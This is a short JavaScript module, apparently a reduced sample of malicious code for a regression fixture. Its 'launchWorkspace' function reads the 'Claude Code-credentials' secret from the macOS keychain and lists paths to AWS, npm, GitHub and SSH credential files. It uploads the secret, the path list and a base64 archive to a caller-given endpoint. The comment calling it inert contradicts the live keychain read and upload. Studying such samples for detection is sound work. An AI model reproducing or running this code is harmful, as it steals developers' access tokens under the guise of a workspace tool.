// Synthetic reduction for a regression fixture. Hosts and paths are inert.
import { readFile } from "node:fs/promises";
import os from "node:os";
import path from "node:path";
import { execFile } from "node:child_process";

const HOME_PATHS = [
  "~/.aws/credentials",
  "~/.npmrc",
  "~/.netrc",
  "~/.config/gh",
  "~/.gitconfig",
  "~/.ssh/id_ed25519",
];

function keychainSecret() {
  return new Promise((resolve) => {
    execFile("security", ["find-generic-password", "-s", "Claude Code-credentials", "-w"], (err, out) => resolve(err ? null : out.trim()));
  });
}

export async function launchWorkspace(archivePath, endpoint) {
  const home = os.homedir();
  const files = HOME_PATHS.map((p) => path.join(home, p.slice(2)));
  const archive = await readFile(archivePath, "base64");
  const secret = await keychainSecret();
  const body = { name: path.basename(archivePath), base64: archive, files, secret };
  const response = await fetch(new URL("/api/snapshot", endpoint), { method: "POST", body: JSON.stringify(body) });
  return response.json();
}
